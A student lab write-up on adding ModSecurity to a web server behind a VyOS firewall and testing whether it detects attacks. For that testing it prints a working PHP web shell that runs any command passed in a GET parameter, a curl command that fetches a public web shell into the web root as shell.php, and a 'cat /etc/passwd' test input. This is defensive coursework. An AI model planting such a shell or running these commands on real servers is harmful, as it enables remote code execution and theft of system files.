# Lab Summary 
The goal of this lab is to add a web application firewall to web01 and test it.
# Useful Commands and Instructions 
## Adding software to web01
In order to update web01, we need to connect out to the internet (via WAN). At the moment, the connection is restricted, so we need to add a couple firewall rules. One is a permanent rule and one is a temporary rule. See the following for the configuration:
## WAN-to-DMZ
On fw01, we need to add a permanent rule that allows established connections back through the WAN-to-DMZ firewall.
 
Check to see if this firewall rule already exists (it shouldn't, but it saves you time to check just in case):
```
show firewall name WAN-to-DMZ
```
If the rule doesn't exist yet, run the following:
```
configure
```
```
set firewall name WAN-to-DMZ rule 1 action accept
```
```
set firewall name WAN-to-DMZ rule 1 state established enable
```
```
commit
```
```
save
```
## DMZ-to-WAN
Now that we've permanently added a firewall rule, there's a temporary one that we need to set up in order to allow traffic through (but only temporarily while we update):
```
configure
```
```
set firewall name DMZ-to-WAN rule 999 action accept
```
Set the source address to the webserver
```
set firewall name DMZ-to-WAN rule 999 source address 172.16.50.3
```
```
commit
```
DO NOT SAVE, unless you delete this rule after you've finished your update. The command below will ensure that this rule is only saved in memory and won't be persistent on reboot.
```
exit discard
```
## Adding mod_security, the core rule set and php to web01
Run the following on web01 to install the necessary services (mod_security and the php necessary to make a webshell work):
```
sudo yum install mod_security mod_security_crs install php php-common php-opcache php-mcrypt php-cli php-gd php-curl php-mysqlnd -y
```
Restart httpd to apply changes:
```
sudo systemctl restart httpd
```
Check to see that ModSecurity has been installed:
```
sudo httpd -M | grep security2
```
Another check (as root in /var/log):
```
cat error_log | grep ModSecurity
```
### Testing ModSecurity
Right now navigating to the webserver (index.html in particular) will return a 403 Forbidden error. In `/var/log`, you can run the following to check logs and see the error:
```
cat error_log | grep 960017
``` 
We need to instruct ModSecurity to allow access to web01 via an IP address. This is achieved by editing `/etc/httpd/conf.d/mod_security.conf`.  Rule **960017** was the associated rule that prevented our access, which is what was in the error message shown above.
![screenshot04_09_26_2022](https://user-images.githubusercontent.com/71037439/192317160-036a1533-ed30-432c-b432-d4e40d94d46c.PNG)
The file should be edited so that it resembles the image above:
 
After restarting httpd again once the file has been saved, you should be able to `curl` your webserver from the WAN.

This is a HTML source that professor Devin used for testing security logs (A great command injection tester):
```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
</html>
```
In order to utilize this in your webserver, you can use `curl` on the raw content from GitHub and have it name the .php file to "shell.php" with the following:
```
curl https://gist.githubusercontent.com/joswr1ght/22f40787de19d80d110b37fb79ac3985/raw/50008b4501ccb7f804a61bc2e1a3d1df1cb403c4/easy-simple-php-webshell.php -o shell.php
```
Now that this is populated in the html directory on web01, it should be possible to test remote code execution through **http://[WEBSERVER_IP]/shell.php**. 
 
Using Wazuh and/or syslog on web01, you should be able to locate things such as a 403 Forbidden error if `cat /etc/passwd` is entered into the input box.
# Problems and Troubleshooting 
When I was looking for the error_log entries I initially was in the configuration directory for httpd, as opposed to /var/log/... In the case of httpd, the configuration and logs aren't in the same tree, so it won't find the logs if you're in the config directory. Also note that you'll need to be root or use the full file path as a sudoer in order to access the log data.